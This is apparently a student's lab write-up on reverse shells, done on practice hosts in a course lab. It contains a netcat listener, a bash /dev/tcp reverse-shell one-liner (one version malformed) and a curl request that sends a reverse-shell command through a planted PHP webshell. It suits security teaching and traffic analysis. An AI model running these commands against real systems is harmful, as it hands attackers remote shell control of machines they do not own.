# Class Activity 8.2 - Reverse Shells

A reverse shell occurs when we convince the target to connect to the attacker.  This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules.  Even so, Windows 10 will present us with a problem.

In the spirit of living off the land, we will spend some time using target native tools (as opposed to uploading or installing nc on the target) to create a command and control channel between the target and kali.  The "target" is not actually a pen testing target but just a generic Rocky 8.5 Linux server that we can practice on.  Some exercises will leverage our previously exploited system

## Bash Reverse Shell on Linux

1. Login to sec335-rocky(10.0.17.200) from kali using ssh and your cyber.local credentials.

`ssh ina.fricke@cyber.local@10.0.17.200`

<img width="681" height="189" alt="image" src="https://github.com/user-attachments/assets/cc750e39-849b-4d16-bca1-707e1358ebd5" />

2. Determine your ip address for your kali vm's eth0

`ip addr`

10.0.17.106/24

3. On Kali, Create a nc listener on 4449/tcp

`nc -lvp 4449/tcp`

4. On Rocky Use a native bash reverse shell to connect back to your listener

`/bin/bash -i >&  echo >/dev/tcp/10.0.17.106/4449 0>&1`

What is the zero directing to?

0>&1 means: "Redirect stdin (0) to wherever stdout (1) is going"

What is -i? 

The -i flag stands for interactive mode. It tells bash to run as an interactive shell, which means:It processes commands from the input stream, It reads .bashrc and other interactive configuration files, It provides a prompt-like environment

5. Interact with sec335-rocky over your kali nc session.

<img width="497" height="93" alt="image" src="https://github.com/user-attachments/assets/a363499f-5a5c-442a-b57d-ba23f6a051aa" />

### Traffic Analysis of bash reverse shell

tcp.port ==4449 > right click > follow > tcp stream

### Reverse Shell 

A simple backdoor was already on the server.

The curl command 
`curl http://10.0.5.25/upload/simple-backdoor.php?cmd=%2Fbin%2Fbash+-i+%3E%26+%2Fdev%2Ftcp%2F10.0.17.106%2F4449+0%3E%261`

You send a bash command to the webshell via the ?cmd= parameter

The webshell executes: /bin/bash -i >& /dev/tcp/10.0.17.106/4449 0>&1

This tells it: "Start bash and connect it to 10.0.17.106 port 4449"

Then send whatever command you want through the URL.

***

Deliverable 1. Run wireshark, create a capture filter on 4449/tcp and capture a command or two entered through the nc session. Provide a screenshot showing the followed tcp stream, similar to the screenshot below.

<img width="1490" height="811" alt="image" src="https://github.com/user-attachments/assets/14907381-4ef1-41cf-a754-973ef0c6b936" />

Deliverable 2. Try this out on Pippen by leveraging an uploaded webshell or reverse shell on pippen to run a similar command to connect back to a listener. You may need to upload a small shell script to make this happen, particularly if you are using the simple-backdoor.php script. Provide a screenshot similar to the one below that shows you invoking the reverse shell on the target via curl or your web browser and catching the connection on your kali box.

<img width="955" height="224" alt="image" src="https://github.com/user-attachments/assets/0499e87e-ae3e-4b5b-9d4f-edd9ad3b0d1a" />

<img width="483" height="211" alt="image" src="https://github.com/user-attachments/assets/6b066e4d-39ac-4804-b1d4-718242d80f90" />



